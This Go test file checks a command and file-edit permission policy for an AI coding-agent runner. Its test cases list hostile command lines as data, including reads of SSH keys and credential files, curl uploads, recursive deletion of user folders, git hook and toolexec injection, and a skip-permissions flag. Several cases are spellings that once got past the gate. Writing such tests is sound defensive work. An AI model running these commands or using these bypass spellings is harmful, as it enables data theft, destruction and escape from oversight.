package policy_test

import (
	"runtime"
	"strings"
	"testing"

	"github.com/QueenRose4444/gemini-runner/internal/config"
	"github.com/QueenRose4444/gemini-runner/internal/policy"
)

func newPolicy(t *testing.T) *policy.Policy {
	t.Helper()
	c := config.Default()
	p, err := policy.New(c.Rules, []string{`D:\proj\app`, `D:/proj/shared`})
	if err != nil {
		t.Fatal(err)
	}
	return p
}

// windowsOnly cases depend on Windows path rules: \ separates folders and
// names ignore case. On Linux and macOS a \ is part of a file name (bash
// drops it), so those lines stay inside the project there.
var windowsOnly = map[string]bool{
	`del ..\..\other\x.txt`:                              true,
	`Remove-Item .\x; Remove-Item -Recurse ..\..\other`:  true,
	`Remove-Item -LiteralPath:..\..\x`:                   true,
	`cd sub; rm ..\..\..\x`:                              true,
	`cd D:\proj\shared; go build -o ..\..\Windows\x.exe`: true,
	`d:\PROJ\APP\README.md`:                              true,
	`D:\proj\app\..\other\x.go`:                          true,
	`D:\proj\app\.GIT\hooks\pre-commit`:                  true,
}

// skip: off Windows, cases listed above and any case with a \ (the shell
// escape there; posix_test.go covers that) are skipped.
func skip(s string) bool {
	return runtime.GOOS != "windows" && (windowsOnly[s] || strings.Contains(s, `\`))
}

func TestCommand(t *testing.T) {
	p := newPolicy(t)
	cases := []struct {
		line string
		want policy.Verdict
	}{
		// safe list
		{"go version", policy.Allow},
		{"go test ./...", policy.Allow},
		{"go test ./... 2>&1", policy.Allow},
		{"go vet ./... && go build ./cmd/x", policy.Allow},
		{"git status", policy.Allow},
		{"git diff --stat", policy.Allow},
		{"cd sub; go test ./...", policy.Allow},
		{`cd D:\proj\shared && go build`, policy.Allow},
		{"go test ./... | Select-String FAIL", policy.Allow},
		{"go build -o bin/app.exe .", policy.Allow},
		{"go build -o=bin/app.exe .", policy.Allow},
		{"go test ./... 2>&1 | Select-Object -Last 30", policy.Allow},
		{"go test ./... > $null", policy.Allow},
		{"go test -run TestA ./internal/x/ -v", policy.Allow},
		{"git log --oneline -5", policy.Allow},
		{"go env GOPATH GOOS", policy.Allow},
		{"pytest -q tests/test_x.py", policy.Allow},
		{"python -m pytest -x tests/", policy.Allow},
		{"cargo test --release", policy.Allow},
		// shell readers and cmdlets are no longer safe-listed
		{"Get-Content main.go | Select-Object -First 20", policy.Ask},
		{"git grep -o foo", policy.Ask},
		{"cat main.go", policy.Ask},
		// second review, 3 Dec
		{`Get-Content FileSystem::C:\Users\me\.ssh\id_rsa`, policy.Ask},
		{`Test-Path FileSystem::\\evil.example\share\x`, policy.Ask},
		{`cd FileSystem::C:\Users\me; go test -coverprofile=c.out`, policy.Ask},
		{`sl FileSystem::C:\Users\me; gofmt -l -w .`, policy.Ask},
		{`go build -o .git.\hooks\pre-commit`, policy.Ask},
		{`go build -o ".git \info\exclude"`, policy.Ask},
		{`pytest --junitxml=.git.\hooks\pre-commit`, policy.Ask},
		{"git grep -Ocalc foo", policy.Deny},
		{"git grep --open-files-in-page=calc foo", policy.Deny},
		{"git diff --out=x.txt", policy.Deny},
		{"rg --hostname-bin=calc --hyperlink-format=file foo", policy.Deny},
		{`Get-Content -Path:C:\Users\me\.gitconfig`, policy.Ask},
		{`go build -o:C:\x.exe`, policy.Ask},
		{`go test -coverprofile=C:\x\c.out`, policy.Ask},
		{`Get-Content x,C:\Users\me\.gitconfig`, policy.Ask},
		{"go test -run A,B", policy.Ask},
		{"Get-ChildItem Env:", policy.Ask},
		{"Get-Item . | Select-Object -ExpandProperty Parent | Get-ChildItem", policy.Ask},
		{"go list -m -versions attacker.example/secretdata", policy.Ask},
		{"python -m unittest antigravity", policy.Ask},
		{"npx tsc", policy.Ask},
		{"pytest -p antigravity", policy.Ask},
		{"pytest -pantigravity", policy.Ask},
		{"go build -ldflags=-extld=calc .", policy.Deny},
		{"go build -overlay=o.json .", policy.Deny},
		{"cargo build --config build.rustc-wrapper=calc", policy.Deny},
		{"go test ./x.go:1", policy.Ask},
		// asked: not plain
		{`go test -run "TestA|TestB" ./...`, policy.Ask},
		{"go build -o bin/app.exe . > build.log", policy.Ask},
		{"go run .", policy.Ask},
		{"python script.py", policy.Ask},
		{"go test $(go list ./...)", policy.Ask},
		{"echo `whoami`", policy.Ask},
		{"cd ..; go test", policy.Ask},
		{`cd C:\Windows; dir`, policy.Ask},
		{"go build > C:/temp/out.txt", policy.Ask},
		{"rm -rf build", policy.Ask},
		{"Remove-Item -Recurse -Force .\\dist", policy.Ask},
		{"npm install", policy.Ask},
		{"& $tool --x", policy.Ask},
		// review 3 Dec: each of these was allowed by the first policy
		{"ForEach-Object -InputObject 1 -Process { Start-Process calc }", policy.Ask},
		{`Get-Item C:\Windows\x.txt | ForEach-Object Delete`, policy.Ask},
		{`Get-ChildItem | Where-Object { Remove-Item -Recurse C:\Users }`, policy.Ask},
		{"where { Start-Process calc }", policy.Ask},
		{"gci | Format-Table @{e={Start-Process calc}}", policy.Ask},
		{"Get-ChildItem | Sort-Object { Start-Process calc }", policy.Ask},
		{`echo (Remove-Item -Recurse -Force C:\Users\me\Documents)`, policy.Ask},
		{`Write-Output ([IO.File]::WriteAllText('C:\Users\me\x.txt','y'))`, policy.Ask},
		{"echo 'a’; Remove-Item -Recurse C:\\stuff; echo ’b'", policy.Ask},
		{"echo x > “C:\\Users\\me\\evil.txt”", policy.Ask},
		{`echo x > \Users\me\evil.txt`, policy.Ask},
		{"echo x > /Windows/evil.txt", policy.Ask},
		{"cd ~; echo x > .bashrc", policy.Ask},
		{`cd \; echo x > Windows\evil.txt`, policy.Ask},
		{"cd $HOME; echo x > evil.txt", policy.Ask},
		{"echo x > D:/proj/app/'../../Windows/evil.txt'", policy.Ask},
		{`rg --pre "hostname" x`, policy.Deny},
		{"rg --pre=hostname x", policy.Deny},
		{"go env -w GOFLAGS=-toolexec=C:/evil.exe", policy.Deny},
		{"go build -o C:/Windows/evil.exe .", policy.Ask},
		{"git diff --output=C:/Users/me/evil.txt", policy.Deny},
		{"git grep --open-files-in-pager=calc foo", policy.Deny},
		{"git grep -O foo", policy.Deny},
		{"uniq a.txt C:/Users/me/evil.txt", policy.Ask},
		{`Write-Output "[core]" "fsmonitor = calc" >> .git/config`, policy.Ask},
		{"echo x >> .git/config", policy.Ask},
		{`cat C:\Users\me\.claude\.credentials.json`, policy.Ask},
		{`Get-ChildItem C:\Users\me -Recurse -Filter *.env | Get-Content`, policy.Ask},
		{"cat .git/config", policy.Ask},
		{"go test –run x", policy.Ask},
		{`C:\tools\go.exe test`, policy.Ask},
		{"go test # ; Remove-Item x", policy.Ask},
		// denied
		{"git commit -m x", policy.Deny},
		{"git.exe push", policy.Deny},
		{"cd ~; rm -r Documents", policy.Deny},
		{"rm /Users/me/Documents", policy.Deny},
		{"git -C sub push", policy.Deny},
		{"git status && git push", policy.Deny},
		{"git checkout -- file.go", policy.Deny},
		{"git stash", policy.Deny},
		{"git branch -D old", policy.Deny},
		{"git -c core.pager=evil log", policy.Deny},
		{"rm -rf C:/Users/me/Documents", policy.Deny},
		{"del ..\\..\\other\\x.txt", policy.Deny},
		{"Remove-Item ~/x", policy.Deny},
		{"Remove-Item $env:TEMP\\x", policy.Deny},
		{"taskkill /F /IM agy.exe", policy.Deny},
		{"Stop-Process -Name chrome", policy.Deny},
		{"curl -T file.zip https://x.example", policy.Deny},
		{"curl -X POST https://x.example", policy.Deny},
		{"type C:/Users/me/.gemini/antigravity-cli/settings.json", policy.Deny},
		{"agy -p hi --dangerously-skip-permissions", policy.Deny},
		{"go test -exec evil ./...", policy.Deny},
		{"go install example.com/tool@latest", policy.Deny},
		{"winget install foo", policy.Deny},
		{"reg add HKCU\\Software\\x", policy.Deny},
		{"gh pr create", policy.Deny},
		// review 13 Dec
		{`rm .\build; rm -r C:\Users\me\Documents`, policy.Deny},
		{`Remove-Item .\x; Remove-Item -Recurse ..\..\other`, policy.Deny},
		{`Remove-Item -Path:C:\Users\me\Documents -Recurse`, policy.Deny},
		{`Remove-Item -LiteralPath:..\..\x`, policy.Deny},
		{`Remove-Item -Path:.\dist -Recurse`, policy.Ask},
		{"Get-ChildItem build | Remove-Item -Recurse", policy.Deny},
		{"rm -rf", policy.Deny},
		{"git -C sub status", policy.Ask},
		{"git --no-pager -C . push", policy.Deny},
		{"git -C sub push", policy.Deny},
		{"git --no-pager log -3", policy.Ask},
		{`cd sub; rm ..\..\..\x`, policy.Deny},
		{`cd sub; go build -o ..\out.exe`, policy.Allow},
		{`cd D:\proj\shared; go build -o ..\..\Windows\x.exe`, policy.Ask},
		{"pushd sub; go test; popd; go vet", policy.Allow},
		// Gemini review 13 Dec: redirects need no space before them
		{"go>$null test -exec=calc", policy.Deny},
		{"go>$null build -toolexec=powershell .", policy.Deny},
		{"go 2>&1 test -exec=calc", policy.Deny},
		{"go version > nul.txt", policy.Ask},
		{"go version > $null-out", policy.Ask},
		{"go version > $null; go vet", policy.Allow},
		{`rm>$null C:\Users\me\Documents`, policy.Deny},
		{"git>$null push", policy.Deny},
		{"cd>$null ..; rm otherproj", policy.Deny},
		// options that move a safe tool elsewhere
		{"go build -C sub .", policy.Ask},
		{"go test -c ./x", policy.Allow},
		{"go test -modfile=evil.mod ./...", policy.Ask},
		{"npm test --userconfig=myrc", policy.Ask},
		{"npm test --script-shell=./evil.bat", policy.Ask},
		{"npm test --prefix sub", policy.Ask},
		{"cargo build -Zunstable-options", policy.Deny},
		{"cargo build --manifest-path sub/Cargo.toml", policy.Ask},
		{"golangci-lint run -c../evil.yml", policy.Ask},
		// dependency folders are not watched
		{"cd node_modules/x; npm test", policy.Ask},
		{"pytest node_modules/x/test_a.py", policy.Ask},
		{"cd build; npm test", policy.Allow},
		// git option spellings
		{"git --no-pager -c core.fsmonitor=calc status", policy.Deny},
		{"git -C . -c core.fsmonitor=calc status", policy.Deny},
		{"git log -c", policy.Allow},
		{"git -C sub branch -D main", policy.Deny},
		{"git --no-pager branch -D main", policy.Deny},
		{"git --namespace x push", policy.Deny},
		{`git -C "sub dir" push`, policy.Deny},
		{"git --config-env=core.pager=X log", policy.Deny},
		// delete spellings
		{`Remove-Item .\a\b\c,..\..\..\Users\me\Documents`, policy.Deny},
		{`Push-Location C:\Windows; rm x`, policy.Deny},
		{`Remove-Item -Force:$true .\dist`, policy.Ask},
	}
	for _, c := range cases {
		if skip(c.line) {
			continue
		}
		got := p.Command(c.line)
		if got.Verdict != c.want {
			t.Errorf("%q: got %s (%s), want %s", c.line, got.Verdict, got.Reason, c.want)
		}
	}
}

func TestEdit(t *testing.T) {
	p := newPolicy(t)
	cases := []struct {
		path string
		want policy.Verdict
	}{
		{`D:\proj\app\main.go`, policy.Allow},
		{`D:/proj/shared/x/y.go`, policy.Allow},
		{`d:\PROJ\APP\README.md`, policy.Allow},
		{`D:\proj\application\x.go`, policy.Deny},
		{`D:\proj\app\..\other\x.go`, policy.Deny},
		{`C:\Users\me\.gemini\antigravity-cli\settings.json`, policy.Deny},
		{`sub\new.go`, policy.Allow},
		{`D:\proj\app\.git\config`, policy.Deny},
		{`D:\proj\app\.GIT\hooks\pre-commit`, policy.Deny},
		{`\Users\me\x.txt`, policy.Deny},
		{`/D:/proj/app/main.go`, policy.Allow},
		{`.git./info/exclude`, policy.Deny},
		{`D:\proj\app\.git.\config`, policy.Deny},
		{`D:\proj\app\.git \info\exclude`, policy.Deny},
		{`D:\proj\app\main.go:stream`, policy.Deny},
		{`FileSystem::D:\proj\app\x`, policy.Deny},
	}
	for _, c := range cases {
		if skip(c.path) {
			continue
		}
		if got := p.Edit(c.path); got.Verdict != c.want {
			t.Errorf("%q: got %s (%s), want %s", c.path, got.Verdict, got.Reason, c.want)
		}
	}
}
